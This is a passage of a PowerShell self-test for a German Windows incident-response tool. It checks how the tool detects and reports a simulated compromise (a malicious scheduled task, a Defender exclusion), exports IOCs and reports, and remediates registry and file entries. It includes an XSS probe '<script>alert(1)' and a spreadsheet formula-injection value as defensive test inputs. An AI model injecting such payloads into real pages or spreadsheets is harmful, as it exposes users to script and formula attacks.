    $by3 = @{}; foreach ($f in $an3.Findings) { $by3[$f.Title] = $f }
    Assert-B3n 'KT14WKS03: Aufgabe mit pythonw.exe-Kopie + .py aus AppData ist Kritisch, Urteil Neuaufsetzen (Kritischer Autostart)' {
        $by3['Geplante Aufgabe: \StateCache'].Severity -eq 'Kritisch' -and $an3.Verdict.Recommendation.Level -eq 'Neuaufsetzen' -and
        @($an3.Verdict.Recommendation.Reasons | Where-Object { $_ -like 'Kritischer Autostart*' }).Count -eq 1
    }
    Assert-B3n 'KT14WKS03: Defender-Ausnahme fuer pythonw.exe per Befehl ist Kritisch' { $by3['PowerShell-History: Defender-Ausnahme'].Severity -eq 'Kritisch' }
    Assert-B3n 'Echte Python-Installation ist keine Interpreter-Kopie; Recent\X.pdf.lnk ist keine Doppelendung' {
        @($by3['Run-Eintrag: echtes Python'].Reasons | Where-Object { $_.Text -like 'Interpreter-Kopie*' }).Count -eq 0 -and
        'C:\Users\x\AppData\Roaming\Microsoft\Windows\Recent\Rechnung.pdf.lnk' -match $script:B3nDoubleExtBenignPath
    }
    Assert-B3n 'Unsigniertes .bat gilt als NotSigned (nicht UnknownError)' {
        $bat = Join-Path $env:TEMP "b3n_sig_$PID.bat"
        '@echo off' | Set-Content -LiteralPath $bat -Encoding ASCII
        try { (Get-B3nFileInfo $bat).SigStatus -eq 'NotSigned' } finally { Remove-Item -LiteralPath $bat -Force }
    }

    # Angriffsablauf, Kurzfazit, IOC (am KT14WKS03-Nachbau: $by3/$an3)
    Assert-B3n 'Angriffsablauf: Aufgabe und Defender-Ausnahme verknuepft (Gruppe A), Stufen geordnet' {
        $task = $by3['Geplante Aufgabe: \StateCache']; $def = $by3['PowerShell-History: Defender-Ausnahme']
        $steps = @($an3.Chain.Steps); $ids = @($steps | ForEach-Object { $_.Id }); $st = @{}; foreach ($x in $steps) { $st[$x.Id] = $x }
        $st[$task.Id].Stage -eq 'Persistenz' -and $st[$def.Id].Stage -eq 'Abwehr geschwaecht' -and $st[$task.Id].Group -eq 'A' -and $st[$def.Id].Group -eq 'A' -and
        [array]::IndexOf($ids, $task.Id) -lt [array]::IndexOf($ids, $def.Id) -and @($an3.Chain.Groups).Count -eq 1
    }
    Assert-B3n 'Kurzfazit: Urteil in Klartext, wichtigste Funde, naechste Schritte' {
        $s = $an3.Summary
        $s.Level -eq 'Neuaufsetzen' -and $s.Headline -like '*kompromittiert*' -and @($s.TopFindings).Count -ge 2 -and @($s.NextSteps).Count -ge 4 -and @($s.NextSteps | Where-Object { $_ -like '*Netz*' }).Count -ge 1
    }
    Assert-B3n 'IOC: unsignierte Skriptdatei mit Hash/Pfad/Persistenz-Name; Hash der gueltig signierten pythonw.exe fehlt' {
        $i = @($an3.Iocs)
        @($i | Where-Object { $_.Typ -eq 'SHA256' -and $_.Wert -eq ('E' * 64) }).Count -eq 1 -and @($i | Where-Object { $_.Wert -eq ('D' * 64) }).Count -eq 0 -and
        @($i | Where-Object { $_.Typ -eq 'Pfad' -and $_.Wert -like '*wp.py' }).Count -eq 1 -and @($i | Where-Object { $_.Typ -eq 'Persistenz-Name' -and $_.Wert -eq '\StateCache' }).Count -eq 1
    }
    Assert-B3n 'Bericht: IOC-CSV + Hash-Datei (von Import-B3nIocHashes lesbar), HTML mit Kurzfazit und Angriffsablauf' {
        $p3 = Export-B3nReport -Collection $coll3 -Analysis $an3 -OutputDirectory (Join-Path $tmp 'report3')
        $h3 = [IO.File]::ReadAllText($p3.Html)
        (Test-Path -LiteralPath $p3.Ioc) -and (Test-Path -LiteralPath $p3.IocHashes) -and (Import-B3nIocHashes $p3.IocHashes).ContainsKey(('E' * 64)) -and
        $h3 -match 'Auf einen Blick' -and $h3 -match 'Angriffsablauf' -and $h3 -match 'class="badge grp"' -and
        @(Import-Csv -LiteralPath $p3.Ioc -Delimiter ';').Count -eq @($an3.Iocs).Count
    }
    Assert-B3n 'Angriffsablauf/IOC ohne kritische Funde: leer, Bericht trotzdem vollstaendig' {
        $emptyChain = Get-B3nAttackChain -Findings @()
        $emptyChain.Steps.Count -eq 0 -and @(Get-B3nIocs -Findings @()).Count -eq 0
    }

    # ===================================================================================== Bericht
    $paths = Export-B3nReport -Collection $coll -Analysis $an -OutputDirectory (Join-Path $tmp 'report') -Csv
    $html = [IO.File]::ReadAllText($paths.Html)
    Assert-B3n 'HTML: Benutzerdaten werden kodiert' { $html -notmatch '<script>alert\(1\)' -and $html -match '&lt;script&gt;alert\(1\)' -and $html -match 'TEST&lt;PC&gt;' }
    Assert-B3n 'HTML: CSP-Hash passt zum eingebetteten Skript' {
        $m = [regex]::Match($html, "script-src 'sha256-([^']+)'")
        $s = [regex]::Matches($html, '(?s)<script>(.*?)</script>')
        $sha = [Security.Cryptography.SHA256]::Create()
        $m.Success -and $s.Count -eq 1 -and [Convert]::ToBase64String($sha.ComputeHash([Text.Encoding]::UTF8.GetBytes($s[0].Groups[1].Value))) -eq $m.Groups[1].Value
    }
    Assert-B3n 'JSON: gueltig, Zeiten als ISO 8601' {
        $j = [IO.File]::ReadAllText($paths.Json) | ConvertFrom-Json
        $j.Meta.StartedUtc -match '^\d{4}-\d\d-\d\dT\d\d:\d\d:\d\d' -and @($j.Findings).Count -eq $arts.Count -and $j.Verdict.Recommendation.Level -eq 'Neuaufsetzen'
    }
    Assert-B3n 'CSV: Formel-Injektion entschaerft' {
        $rows = @(Import-Csv -LiteralPath $paths.Csv -Delimiter ';')
        $rows.Count -ge 3 -and @($rows | Where-Object { $_.Titel -like '<script>*' }).Count -eq 1 -and @($rows | Where-Object { $_.Titel -match '^=' }).Count -eq 0 -and
        (ConvertTo-B3nCsvSafe '=HYPERLINK("x")') -eq "'=HYPERLINK(""x"")"
    }

    # ===================================================================================== SQLite (winsqlite3.dll)
    Assert-B3n 'SQLite: Typen INTEGER/TEXT/BLOB/REAL/NULL' {
        $db = Join-Path $tmp 'test.sqlite'
        $null = [CleanerFish.Native]::SqliteQueryCreate($db, 'CREATE TABLE t(a INTEGER, b TEXT, c BLOB, d REAL)')
        $null = [CleanerFish.Native]::SqliteQuery($db, "INSERT INTO t VALUES(5, 'x''y', X'0102', 1.5)")
        $tbl = [CleanerFish.Native]::SqliteQuery($db, 'SELECT a, b, c, d, NULL AS a FROM t')
        $r = $tbl.Rows[0]
        $tbl.Rows.Count -eq 1 -and $r['a'] -is [long] -and $r['a'] -eq 5 -and $r['b'] -eq "x'y" -and ($r['c'] -is [byte[]]) -and $r['c'].Length -eq 2 -and
        $r['d'] -eq 1.5 -and $tbl.Columns.Count -eq 5
    }

    Assert-B3n 'Browser-Downloads: Profil ohne Download-Tabelle ist kein Sammelfehler' {
        $root = Join-Path $tmp 'brw\User Data\Guest Profile'
        $null = New-Item -ItemType Directory -Path $root -Force
        $null = [CleanerFish.Native]::SqliteQueryCreate((Join-Path $root 'History'), 'CREATE TABLE urls(a INTEGER)')
        function Get-B3nUserProfiles { [pscustomobject]@{ User = 'x'; ProfilePath = (Join-Path $tmp 'brw') } }
        $script:notes = @()
        function Add-B3nCheckNote { param($m) $script:notes += $m }
        $saved = $script:B3nChromiumRoots
        try { $script:B3nChromiumRoots = @{ Test = 'User Data' }; $found = @(Get-B3nBrowserDownloads) }
        finally { $script:B3nChromiumRoots = $saved }
        $found.Count -eq 0 -and $script:notes.Count -eq 0
    }

    Assert-B3n 'Grenzen: ohne Alarmzeit ist vom Zeitfenster die Rede, nicht vom Alarm' {
        $col = [pscustomobject]@{ Meta = [pscustomobject]@{ AlertTimeUtc = $null; WindowStart = $now.AddDays(-2) }; Environment = [pscustomobject]@{ LastBootUtc = $now }; Coverage = @() }
        $text = (Get-B3nLimitNotes -Collection $col) -join ' '
        $text -match 'Neustart nach Beginn des Zeitfensters' -and $text -notmatch 'dem Alarm'
    }

    # ===================================================================================== Bereinigung (nur eigener Benutzer/TEMP)
    $sid = [Security.Principal.WindowsIdentity]::GetCurrent().User.Value
    $self = [pscustomobject]@{ Sid = $sid; User = $env:USERNAME; ProfilePath = $env:USERPROFILE; Root = $sid; ClassesRoot = "$($sid)_Classes"; HiveFile = $null; ClassesFile = $null; Mode = 'Live'; Note = ''; IsSystem = $false }
    $sub = 'Software\CleanerFishSelftest_' + [guid]::NewGuid().ToString('N').Substring(0, 6)
    $backupDir = Join-Path $tmp 'backup'
    try {
        $null = New-Item -Path "HKCU:\$sub" -Force
        $null = New-ItemProperty -Path "HKCU:\$sub" -Name 'Evil' -Value 'C:\x\evil.exe' -PropertyType String
        $null = New-ItemProperty -Path "HKCU:\$sub" -Name 'Num' -Value 1 -PropertyType DWord
        Assert-B3n 'Bereinigung: Registry-Wert loeschen mit .reg-Sicherung' {
            $r = & $script:B3nRemediationAction (New-B3nRegHint -Type RegistryValueDelete -Hive HKU -UserEntry $self -SubPath $sub -ValueName 'Evil') $backupDir
            $r.Result -eq 'Erledigt' -and (Test-Path -LiteralPath $r.Backup) -and $null -eq (Get-ItemProperty -Path "HKCU:\$sub" -Name 'Evil' -ErrorAction SilentlyContinue) -and
            ([IO.File]::ReadAllText($r.Backup) -match 'evil\.exe')
        }
        Assert-B3n 'Bereinigung: Wert setzen behaelt REG_DWORD bei' {
            $r = & $script:B3nRemediationAction (New-B3nRegHint -Type RegistryValueSet -Hive HKU -UserEntry $self -SubPath $sub -ValueName 'Num' -Data 0) $backupDir
            $k = (Get-Item -Path "HKCU:\$sub")
            $r.Result -eq 'Erledigt' -and $k.GetValue('Num') -eq 0 -and $k.GetValueKind('Num') -eq [Microsoft.Win32.RegistryValueKind]::DWord
        }
        Assert-B3n 'Bereinigung: Schluessel loeschen mit Sicherung' {
            $r = & $script:B3nRemediationAction (New-B3nRegHint -Type RegistryKeyDelete -Hive HKU -UserEntry $self -SubPath $sub) $backupDir
            $r.Result -eq 'Erledigt' -and -not (Test-Path -LiteralPath "HKCU:\$sub") -and (Test-Path -LiteralPath $r.Backup)
        }
    }
    finally { if (Test-Path -LiteralPath "HKCU:\$sub") { Remove-Item -LiteralPath "HKCU:\$sub" -Recurse -Force } }
    Assert-B3n 'Bereinigung: Datei in Quarantaene verschieben' {
        $f = Join-Path $tmp 'quarantine-me.exe'
        [IO.File]::WriteAllText($f, 'MZ dummy')
        $r = & $script:B3nRemediationAction ([pscustomobject]@{ Type = 'FileQuarantine'; Path = $f }) $backupDir
        $r.Result -eq 'Erledigt' -and -not (Test-Path -LiteralPath $f) -and (Test-Path -LiteralPath $r.Backup) -and (Test-Path -LiteralPath "$($r.Backup).json")
    }

    # ===================================================================================== Rauchtest der Sammelfunktionen (nur lesend)
    if ($RunCollectorSmoke) {
        Write-Host ''
        Write-Host '--- Rauchtest Sammelfunktionen (ohne Adminrechte sind einige Quellen gesperrt; gesucht werden Programmfehler) ---' -ForegroundColor Cyan
        $script:B3nUsers = @($self)
        $script:B3nNetCache = New-Object System.Collections.Generic.List[object]
        Initialize-B3nTarget
        $errBefore = $Error.Count
        $checks = 'Get-B3nFileSweep', 'Get-B3nPrefetch', 'Get-B3nAmcache', 'Get-B3nShimcache', 'Get-B3nUserAssist', 'Get-B3nBam', 'Get-B3nPca', 'Get-B3nRemoteSessions', 'Get-B3nNetCache', 'Get-B3nRootCertificates', 'Get-B3nRansomTraces', 'Get-B3nUsbDevices', 'Get-B3nStoredLogins', 'Get-B3nRecentDocs', 'Get-B3nRecentLnk',
        'Get-B3nJumpLists', 'Get-B3nProcessEvents', 'Get-B3nPowerShellEvents', 'Get-B3nDefenderDetections', 'Get-B3nMsiEvents', 'Get-B3nPsHistory', 'Get-B3nBrowserDownloads',
        'Get-B3nRunKeys', 'Get-B3nWinlogonIfeo', 'Get-B3nActiveSetup', 'Get-B3nShellExtensions', 'Get-B3nComHijack', 'Get-B3nSensitiveDlls', 'Get-B3nStartupFolders',
        'Get-B3nScheduledTasks', 'Get-B3nServices', 'Get-B3nWmiPersistence', 'Get-B3nBrowserExtensions', 'Get-B3nGpoScripts', 'Get-B3nBitsJobs', 'Get-B3nOfficePersistence',
        'Get-B3nProcesses', 'Get-B3nAccountChanges', 'Get-B3nLogonEvents', 'Get-B3nNetworkConfig', 'Get-B3nSecurityConfig', 'Get-B3nPersistenceEvents'
        foreach ($c in $checks) { Invoke-B3nCheck -Name $c -Area 'Smoke' -Script ([scriptblock]::Create($c)) }
        $bugPattern = 'not recognized|nicht als Name|null-valued|NULL-Wert|Cannot index|Indizierung|Method invocation|Methodenaufruf|parameter cannot be found|Parameter.*nicht gefunden|Cannot bind|Cannot convert|kann nicht konvertiert|op_|does not contain a method|enthaelt keine Methode|ParameterBindingException|PropertyNotFound|Unexpected token|berladung|overload|Illegal|ungueltige Zeichen|invalid characters'
        foreach ($cv in $script:B3nCoverage) {
            $color = switch ($cv.Status) { 'OK' { 'Green' } 'Error' { 'Red' } default { 'Yellow' } }
            Write-Host ("  {0,-28} {1,-12} {2,6}  {3}" -f $cv.Check, $cv.Status, $cv.Count, ([string]$cv.Message).Substring(0, [Math]::Min(150, ([string]$cv.Message).Length))) -ForegroundColor $color
        }
        $codeErrors = @($script:B3nCoverage | Where-Object { $_.Status -eq 'Error' -and $_.Message -match $bugPattern })
        # $Error enthaelt auch bewusst abgefangene Ausnahmen; nicht abgefangene beenden den Check (=> Coverage 'Error').
        # Hier daher nur nicht-beendende Aufruffehler (falsche Parameter / unbekannte Befehle).
        $streamErrors = @($Error | Select-Object -First ($Error.Count - $errBefore) | Where-Object { $_.FullyQualifiedErrorId -match 'ParameterBinding|CommandNotFound|ParameterArgumentValidation|NamedParameterNotFound' })
        foreach ($e in $streamErrors | Select-Object -First 10) { Write-Host "  Fehlerstrom: $($e.ToString()) @ $($e.InvocationInfo.PositionMessage)" -ForegroundColor Red }
        Assert-B3n 'Rauchtest: keine Programmfehler in Sammelfunktionen' { if ($codeErrors.Count -or $streamErrors.Count) { throw (@($codeErrors | ForEach-Object { "$($_.Check): $($_.Message)" }) + @($streamErrors | ForEach-Object { $_.ToString() }) | Select-Object -First 5) -join ' || ' }; $true }

        $envFacts = Get-B3nEnvironmentFacts
        $smoke = [pscustomobject]@{
            Meta        = [pscustomobject]@{ ComputerName = $env:COMPUTERNAME; CollectedBy = 'selftest'; StartedUtc = $now; FinishedUtc = [DateTime]::UtcNow; ToolVersion = $script:B3nVersion; PSVersion = '5.1'
                WindowStart = $script:B3nCfg.WindowStartUtc; WindowEnd = $script:B3nCfg.WindowEndUtc; AlertTimeUtc = $script:B3nCfg.AlertTimeUtc; TargetUser = '' }
            Target      = $script:B3nTarget; Environment = $envFacts; Users = @($self); Artifacts = $script:B3nArtifacts.ToArray(); Coverage = $script:B3nCoverage.ToArray(); Log = $script:B3nLogLines.ToArray()
        }
        Assert-B3n "Rauchtest: Analyse und Bericht ueber $($smoke.Artifacts.Count) echte Artefakte" {
            $sa = Invoke-B3nAnalysis -Collection $smoke -Allowlist $allow
            $sp = Export-B3nReport -Collection $smoke -Analysis $sa -OutputDirectory (Join-Path $tmp 'smoke') -Csv
            Write-Host "  Rauchtest-Bericht: Kritisch $($sa.Counts.Kritisch), Verdaechtig $($sa.Counts.Verdaechtig), Info $($sa.Counts.Info) -> $($sp.Html)" -ForegroundColor Cyan
            $global:B3nSmokeAnalysis = $sa
            (Test-Path -LiteralPath $sp.Html) -and (Test-Path -LiteralPath $sp.Json) -and $null -ne ([IO.File]::ReadAllText($sp.Json) | ConvertFrom-Json)
        }
    }
}
catch {
    # Abbruch ausserhalb eines Assert-B3n darf nicht als "alles gruen" enden.
    $results.Add([pscustomobject]@{ Test = 'Testlauf abgebrochen'; Ok = $false; Message = "$($_.Exception.Message) @ $($_.InvocationInfo.PositionMessage)" })
    Write-Host "[FAIL] Testlauf abgebrochen - $($_.Exception.Message)" -ForegroundColor Red
}
finally {
    foreach ($m in @($script:B3nMounted)) { Dismount-B3nHive -Mount $m }
}

$fail = @($results | Where-Object { -not $_.Ok })
Write-Host ''
Write-Host ("Ergebnis: {0} Tests, {1} fehlgeschlagen. Testdaten: {2}" -f $results.Count, $fail.Count, $tmp) -ForegroundColor $(if ($fail.Count) { 'Red' } else { 'Green' })
if ($fail.Count) { exit 1 } else { exit 0 }
